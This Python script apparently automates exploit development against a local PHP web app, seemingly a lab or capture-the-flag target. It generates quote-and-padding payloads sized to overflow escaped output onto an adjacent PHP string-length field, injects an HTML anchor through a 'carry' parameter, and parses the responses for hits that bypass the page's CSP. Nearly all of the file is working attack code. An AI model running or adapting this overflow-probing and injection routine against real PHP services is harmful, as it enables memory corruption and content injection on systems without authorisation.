#!/usr/bin/env python3
from __future__ import annotations

import json
import http.client
import os
import re
import struct
import urllib.error
import urllib.parse
import urllib.request
from html.parser import HTMLParser
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = f"http://127.0.0.1:{os.environ.get('APP_PORT', '28080')}"
JSON_OUT = ROOT / "60_web_overflow_geometry.json"
TEXT_OUT = ROOT / "60_web_overflow_geometry.out"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


class Tags(HTMLParser):
    def __init__(self) -> None:
        super().__init__(convert_charrefs=False)
        self.tags: list[dict] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        self.tags.append({"tag": tag, "attrs": dict(attrs), "pos": self.getpos()})


def req(path_or_url: str, data: bytes | None = None, headers: dict[str, str] | None = None) -> tuple[int, dict, bytes]:
    url = path_or_url if path_or_url.startswith("http") else BASE + path_or_url
    request = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=8) as res:
            headers_out = dict(res.headers)
            try:
                body = res.read(2_000_000)
            except http.client.IncompleteRead as e:
                body = e.partial or b""
                headers_out["X-Codex-Error"] = "IncompleteRead"
            return res.status, headers_out, body
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(2_000_000)
    except (urllib.error.URLError, http.client.RemoteDisconnected, TimeoutError) as e:
        return 0, {"X-Codex-Error": type(e).__name__ + ":" + str(e)}, b""


def create_note(name: bytes, memo: bytes = b"", slot: str = "codex08-geom") -> str:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=" + urllib.parse.quote_from_bytes(memo).encode(),
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, body_bytes = req(
        "/draft.php",
        body,
        {"Content-Type": "application/x-www-form-urlencoded"},
    )
    loc = headers.get("Location", "")
    if status != 303 or not re.search(r"id=[a-f0-9]{32}", loc):
        raise RuntimeError(f"draft failed status={status} loc={loc!r} body={body_bytes[:200]!r}")
    return loc


def req_size(raw_len: int) -> int:
    return (raw_len + 0x20) & ~7


def modeled_candidates() -> list[tuple[str, bytes, dict]]:
    candidates: list[tuple[str, bytes, dict]] = []
    values = [0x0000, 0x0001, 0x0040, 0x0200, 0x0800, 0x1800]
    # Search for quote/pad shapes whose two marker bytes should land on the next
    # zend_string len field under the simple contiguous-allocation model.
    for q in range(0, 13):
        for pad in range(0, 49):
            raw_len = q + pad + 2
            out_index = 6 * q + pad
            memo_len_index = req_size(raw_len) - 8
            if out_index != memo_len_index:
                continue
            for value in values:
                payload = b"'" * q + b"A" * pad + struct.pack("<H", value)
                candidates.append(
                    (
                        f"model_q{q}_pad{pad}_v{value:04x}",
                        payload,
                        {"q": q, "pad": pad, "value": value, "raw_len": raw_len, "memo_len_index": memo_len_index},
                    )
                )
    # Include the known web raw-carry primitive exactly, plus nearby quote counts.
    for q in [3, 4, 5, 6, 8, 10, 12]:
        for value in [0x0040, 0x0200, 0x1800]:
            payload = b"'" * q + struct.pack("<H", value)
            candidates.append((f"known_near_q{q}_v{value:04x}", payload, {"q": q, "pad": 0, "value": value}))
    return candidates


def analyze(label: str, name: bytes, meta: dict) -> dict:
    carry = (
        f"C08GEOM-{label}<a id=\"codex60_{label}\" name=\"codex60_{label}\" href=\"/drop.php?slot={label}\">carry</a>"
    )
    loc = create_note(name, b"", slot="codex08-geom")
    view = loc + "&" + urllib.parse.urlencode({"carry": carry})
    status, headers, body = req(view)
    text = body.decode("utf-8", "replace")
    parser = Tags()
    parser.feed(text)
    marker = f"C08GEOM-{label}"
    tag_id = f"codex60_{label}"
    interesting = [t for t in parser.tags if t["attrs"].get("id") == tag_id or t["attrs"].get("name") == tag_id]
    csp = headers.get("Content-Security-Policy", "")
    memo_match = re.search(r'<section class="memo">(.*?)</section>', text, re.S)
    memo_region = memo_match.group(1) if memo_match else ""
    return {
        "label": label,
        "meta": meta,
        "status": status,
        "body_len": len(body),
        "csp_nonce_policy": bool(re.search(r"script-src 'nonce-[0-9a-f]{32}'", csp)),
        "marker_pos": text.find(marker),
        "marker_in_memo": marker in memo_region,
        "parsed_marker_tags": interesting,
        "memo_head": memo_region[:600],
        "view": view,
    }


def main() -> int:
    status, _headers, body = req("/")
    if status != 200:
        raise RuntimeError(f"local app unavailable at {BASE}: status={status} body={body[:100]!r}")
    results = [analyze(label, payload, meta) for label, payload, meta in modeled_candidates()]
    hits = [r for r in results if r["marker_pos"] >= 0 or r["parsed_marker_tags"]]
    parsed_hits = [r for r in hits if r["parsed_marker_tags"]]
    summary = {
        "base": BASE,
        "case_count": len(results),
        "hit_count": len(hits),
        "parsed_hit_count": len(parsed_hits),
        "hits": hits,
        "parsed_hits": parsed_hits,
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))
    lines = [
        "# web overflow geometry",
        f"base={BASE}",
        f"case_count={len(results)} hit_count={len(hits)} parsed_hit_count={len(parsed_hits)}",
    ]
    for r in hits[:30]:
        lines.append(
            f"{r['label']}: status={r['status']} body_len={r['body_len']} marker_pos={r['marker_pos']} "
            f"marker_in_memo={r['marker_in_memo']} parsed_tags={len(r['parsed_marker_tags'])} meta={r['meta']}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
